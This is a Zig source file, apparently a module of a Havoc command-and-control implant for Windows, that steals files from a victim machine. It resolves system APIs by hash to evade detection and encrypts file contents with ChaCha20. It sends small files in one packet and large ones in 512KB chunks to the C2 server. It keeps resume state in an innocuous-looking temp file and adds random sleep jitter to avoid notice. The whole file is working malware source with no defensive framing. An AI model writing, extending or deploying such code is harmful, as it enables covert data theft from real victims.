const std = @import("std");
const common = @import("../common.zig");
const defs = @import("../definitions/definitions.zig");
const resolver = @import("../resolver.zig");
const hashes = @import("../definitions/HASHES.zig");
const crypto = @import("../storage/crypto.zig");
const havoc = @import("havoc.zig");
const dbg = common.dbg;

pub const CHUNK_HEADER = extern struct {
    file_id: u64,
    chunk_index: u32,
    total_chunks: u32,
    data_size: u32,
    checksum: u32,
    nonce: [12]u8,
    padding: [4]u8 = [_]u8{0} ** 4, // Explicit padding to reach 40 bytes and satisfy alignment
};

pub const RESUME_STATE = extern struct {
    magic: u32 = 0x53544154,
    file_path_hash: u64,
    last_offset: u64,
    chunk_index: u32,
    key: [32]u8,
    reserved: [16]u8 = [_]u8{0} ** 16,
};

pub const CHUNK_SIZE = 512 * 1024; // 512KB
pub const EXFIL_THRESHOLD = 5 * 1024 * 1024; // 5MB

const INVALID_HANDLE_VALUE = @as(common.HANDLE, @ptrFromInt(0xFFFFFFFFFFFFFFFF));
const FILE_SHARE_READ = 1;
const OPEN_EXISTING = 3;
const CREATE_ALWAYS = 2;
const FILE_ATTRIBUTE_NORMAL = 128;
const GENERIC_READ = 0x80000000;
const GENERIC_WRITE = 0x40000000;

fn getTickCount64() u64 {
    const pGetTickCount64: defs.KERNEL32.G_TICK = @ptrCast(resolver.resolveAPI(defs.HASHES.H_KERNEL32, defs.HASHES.H_GETTICKCOUNT64) orelse return 0);
    return pGetTickCount64();
}

pub fn saveState(state: RESUME_STATE) !void {
    const pCreateFile: defs.KERNEL32.CREATE_FILE = @ptrCast(resolver.resolveAPI(defs.HASHES.H_KERNEL32, defs.HASHES.H_CREATEFILEW) orelse return error.ApiResolutionFailed);
    const pWriteFile: defs.KERNEL32.WRITE_FILE = @ptrCast(resolver.resolveAPI(defs.HASHES.H_KERNEL32, defs.HASHES.H_WRITEFILE) orelse return error.ApiResolutionFailed);
    const pCloseHandle: defs.KERNEL32.C_HANDLE = @ptrCast(resolver.resolveAPI(defs.HASHES.H_KERNEL32, defs.HASHES.H_CLOSEHANDLE) orelse return error.ApiResolutionFailed);

    const filename = std.unicode.utf8ToUtf16LeStringLiteral("sess_049283.tmp");
    const h_file = pCreateFile(filename, GENERIC_WRITE, 0, null, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, null);
    if (h_file == INVALID_HANDLE_VALUE) return error.CreateFileFailed;
    defer _ = pCloseHandle(h_file);

    var bytes_written: u32 = 0;
    if (pWriteFile(h_file, @ptrCast(&state), @sizeOf(RESUME_STATE), &bytes_written, null) == 0) return error.WriteFileFailed;
}

pub fn deleteState() void {
    const pDeleteFile: defs.KERNEL32.DELETE_FILEW = @ptrCast(resolver.resolveAPI(defs.HASHES.H_KERNEL32, defs.HASHES.H_DELETEFILEW) orelse return);
    const filename = std.unicode.utf8ToUtf16LeStringLiteral("sess_049283.tmp");
    _ = pDeleteFile(filename);
}

pub fn startExfiltration(allocator: std.mem.Allocator, file_path: []const u8) !void {
    dbg("Starting exfiltration for: {s}", .{file_path});
    
    const pCreateFile: defs.KERNEL32.CREATE_FILE = @ptrCast(resolver.resolveAPI(defs.HASHES.H_KERNEL32, defs.HASHES.H_CREATEFILEW) orelse return error.ApiResolutionFailed);
    const pGetFileSize: defs.KERNEL32.GET_FILE_SIZE = @ptrCast(resolver.resolveAPI(defs.HASHES.H_KERNEL32, defs.HASHES.H_GETFILESIZE) orelse return error.ApiResolutionFailed);
    const pCloseHandle: defs.KERNEL32.C_HANDLE = @ptrCast(resolver.resolveAPI(defs.HASHES.H_KERNEL32, defs.HASHES.H_CLOSEHANDLE) orelse return error.ApiResolutionFailed);

    var utf16_path: [512:0]u16 = undefined;
    _ = try std.unicode.utf8ToUtf16Le(&utf16_path, file_path);

    const h_file = pCreateFile(&utf16_path, GENERIC_READ, FILE_SHARE_READ, null, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, null);
    if (h_file == INVALID_HANDLE_VALUE) return error.OpenFileFailed;
    defer _ = pCloseHandle(h_file);

    const size = pGetFileSize(h_file, null);
    if (size == 0xFFFFFFFF) return error.GetFileSizeFailed;

    if (size < EXFIL_THRESHOLD) {
        dbg("File size {d} < threshold. Running QuickShot.", .{size});
        try runQuickShot(allocator, h_file, size);
    } else {
        dbg("File size {d} >= threshold. Running FragmentStream.", .{size});
        try runFragmentStream(allocator, h_file, size, file_path);
    }

    // Cleanup session file on success
    deleteState();
    dbg("Exfiltration complete and state cleaned up.", .{});
}

fn getSecureRandom(buffer: []u8) !void {
    const pRtlGenRandom: *const fn (?*anyopaque, u32) callconv(common.WINAPI) bool = @ptrCast(resolver.resolveAPI(defs.HASHES.additiveHash("advapi32.dll"), defs.HASHES.additiveHash("SystemFunction036")) orelse return error.ApiResolutionFailed);
    if (!pRtlGenRandom(buffer.ptr, @as(u32, @intCast(buffer.len)))) return error.RngFailed;
}

fn runQuickShot(allocator: std.mem.Allocator, h_file: common.HANDLE, size: u64) !void {
    const pReadFile: defs.KERNEL32.READ_FILE = @ptrCast(resolver.resolveAPI(defs.HASHES.H_KERNEL32, defs.HASHES.H_READFILE) orelse return error.ApiResolutionFailed);

    const data = try allocator.alloc(u8, size);
    defer allocator.free(data);

    var bytes_read: u32 = 0;
    if (pReadFile(h_file, data.ptr, @as(u32, @intCast(size)), &bytes_read, null) == 0) return error.ReadFileFailed;
    if (bytes_read != size) return error.IncompleteRead;

    // Encrypt before sending
    var key: [32]u8 = undefined;
    var nonce: [12]u8 = undefined;
    try getSecureRandom(&key);
    try getSecureRandom(&nonce);

    crypto.chacha20_xcrypt(key, nonce, 0, data);

    // Send data via Havoc: [Key (32)][Nonce (12)][Data]
    const packet = try allocator.alloc(u8, 32 + 12 + data.len);
    defer allocator.free(packet);
    @memcpy(packet[0..32], &key);
    @memcpy(packet[32..44], &nonce);
    @memcpy(packet[44..], data);

    try havoc.reportTaskOutput(allocator, @as(u32, 0x1337), packet);
}

fn runFragmentStream(allocator: std.mem.Allocator, h_file: common.HANDLE, size: u64, file_path: []const u8) !void {
    const pReadFile: defs.KERNEL32.READ_FILE = @ptrCast(resolver.resolveAPI(defs.HASHES.H_KERNEL32, defs.HASHES.H_READFILE) orelse return error.ApiResolutionFailed);
    const pSetFilePointer: defs.KERNEL32.SET_FILE_PTR = @ptrCast(resolver.resolveAPI(defs.HASHES.H_KERNEL32, defs.HASHES.H_SETFILEPOINTER) orelse return error.ApiResolutionFailed);

    // In 0.16.0, DefaultPrng is in std.Random
    var prng = std.Random.DefaultPrng.init(getTickCount64());
    const rand = prng.random();

    const total_chunks = @as(u32, @intCast((size + CHUNK_SIZE - 1) / CHUNK_SIZE));
    var current_offset: u64 = 0;
    var chunk_index: u32 = 0;

    var key: [32]u8 = undefined;
    try getSecureRandom(&key);

    const buffer = try allocator.alloc(u8, CHUNK_SIZE);
    defer allocator.free(buffer);

    while (current_offset < size) {
        const remaining = size - current_offset;
        const current_chunk_size = @min(@as(u64, CHUNK_SIZE), remaining);

        _ = pSetFilePointer(h_file, @as(i32, @intCast(current_offset)), null, 0);
        
        var bytes_read: u32 = 0;
        if (pReadFile(h_file, buffer.ptr, @as(u32, @intCast(current_chunk_size)), &bytes_read, null) == 0) return error.ReadFileFailed;
        if (bytes_read != current_chunk_size) return error.IncompleteRead;

        var nonce: [12]u8 = undefined;
        try getSecureRandom(&nonce);

        // Encrypt chunk
        crypto.chacha20_xcrypt(key, nonce, chunk_index, buffer[0..current_chunk_size]);

        // Construct header
        const header = CHUNK_HEADER{
            .file_id = hashes.additiveHash(file_path),
            .chunk_index = chunk_index,
            .total_chunks = total_chunks,
            .data_size = @as(u32, @intCast(current_chunk_size)),
            .checksum = crypto.calculateChecksum(buffer[0..current_chunk_size]),
            .nonce = nonce,
        };

        // Combine key, header and data for sending: [Key (32)][CHUNK_HEADER][DATA]
        const packet_size = 32 + @sizeOf(CHUNK_HEADER) + current_chunk_size;
        const packet = try allocator.alloc(u8, packet_size);
        defer allocator.free(packet);

        @memcpy(packet[0..32], &key);
        @memcpy(packet[32 .. 32 + @sizeOf(CHUNK_HEADER)], std.mem.asBytes(&header));
        @memcpy(packet[32 + @sizeOf(CHUNK_HEADER) ..], buffer[0..current_chunk_size]);

        try havoc.reportTaskOutput(allocator, @as(u32, 0x1338), packet);

        current_offset += current_chunk_size;
        chunk_index += 1;

        // Save state for resumption
        try saveState(RESUME_STATE{
            .file_path_hash = hashes.additiveHash(file_path),
            .last_offset = current_offset,
            .chunk_index = chunk_index,
            .key = key,
        });

        // Jitter: sleep between 500ms and 2s
        const jitter_ms = rand.intRangeAtMost(u64, 500, 2000);
        
        const pSleep: *const fn (u32) callconv(common.WINAPI) void = @ptrCast(resolver.resolveAPI(defs.HASHES.H_KERNEL32, defs.HASHES.additiveHash("Sleep")) orelse return);
        pSleep(@as(u32, @intCast(jitter_ms)));
    }
}
